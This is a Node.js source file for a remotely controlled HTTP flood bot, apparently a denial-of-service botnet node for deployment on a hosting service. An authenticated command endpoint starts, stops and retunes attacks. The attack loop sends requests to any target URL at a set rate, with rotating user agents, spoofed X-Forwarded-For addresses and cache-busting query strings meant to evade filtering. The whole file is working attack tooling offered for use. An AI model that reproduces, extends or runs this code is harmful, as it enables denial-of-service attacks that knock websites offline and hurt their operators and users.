// render-bot.js
const express = require('express');
const axios = require('axios');
const app = express();
app.use(express.json());

const AUTH_KEY = process.env.AUTH_KEY || 'your-secret-key';  // Set in Render env vars
let attackActive = false;
let attackConfig = null;
let attackInterval = null;
let stats = { sent: 0, failed: 0, startTime: null };

// Authentication middleware
function auth(req, res, next) {
    const key = req.headers['x-auth-key'];
    if (key !== AUTH_KEY) return res.status(401).json({ error: 'Unauthorized' });
    next();
}

// Generate random headers
function randomHeaders() {
    const userAgents = [
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15',
        'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36'
    ];
    return {
        'User-Agent': userAgents[Math.floor(Math.random() * userAgents.length)],
        'Accept': 'text/html,application/xhtml+xml',
        'Cache-Control': 'no-cache',
        'X-Forwarded-For': `${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}`
    };
}

// Attack function (sends one request)
async function attackRequest() {
    if (!attackActive || !attackConfig) return;
    const { target, method = 'GET', cacheBypass = false } = attackConfig;
    let url = target;
    if (cacheBypass) {
        const sep = url.includes('?') ? '&' : '?';
        url = `${url}${sep}_=${Math.random().toString(36).substring(7)}`;
    }
    try {
        const start = Date.now();
        const res = await axios({ method, url, headers: randomHeaders(), timeout: 5000 });
        stats.sent++;
    } catch (err) {
        stats.failed++;
    }
}

// Continuous attack loop
function startAttackLoop() {
    if (attackInterval) clearInterval(attackInterval);
    const rate = attackConfig.rate || 50; // requests per second
    const intervalMs = 1000 / rate;
    attackInterval = setInterval(attackRequest, intervalMs);
    stats.startTime = Date.now();
    stats.sent = 0;
    stats.failed = 0;
}

// Commands
app.post('/command', auth, (req, res) => {
    const { type, target, config } = req.body;
    if (type === 'start') {
        attackConfig = { target, ...config };
        attackActive = true;
        startAttackLoop();
        res.json({ status: 'started' });
    } else if (type === 'stop') {
        attackActive = false;
        if (attackInterval) clearInterval(attackInterval);
        attackInterval = null;
        res.json({ status: 'stopped' });
    } else if (type === 'update') {
        if (attackActive && attackConfig) {
            attackConfig = { ...attackConfig, ...config };
            // Restart loop with new rate
            startAttackLoop();
            res.json({ status: 'updated' });
        } else {
            res.status(400).json({ error: 'No active attack' });
        }
    } else if (type === 'status') {
        const currentRate = attackActive && stats.startTime ? 
            Math.round(stats.sent / ((Date.now() - stats.startTime) / 1000)) : 0;
        res.json({
            stats: {
                sent: stats.sent,
                failed: stats.failed,
                rate: currentRate
            }
        });
    } else {
        res.status(400).json({ error: 'Unknown command' });
    }
});

// Health check
app.get('/', (req, res) => res.send('Bot online'));

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Bot listening on ${PORT}`));
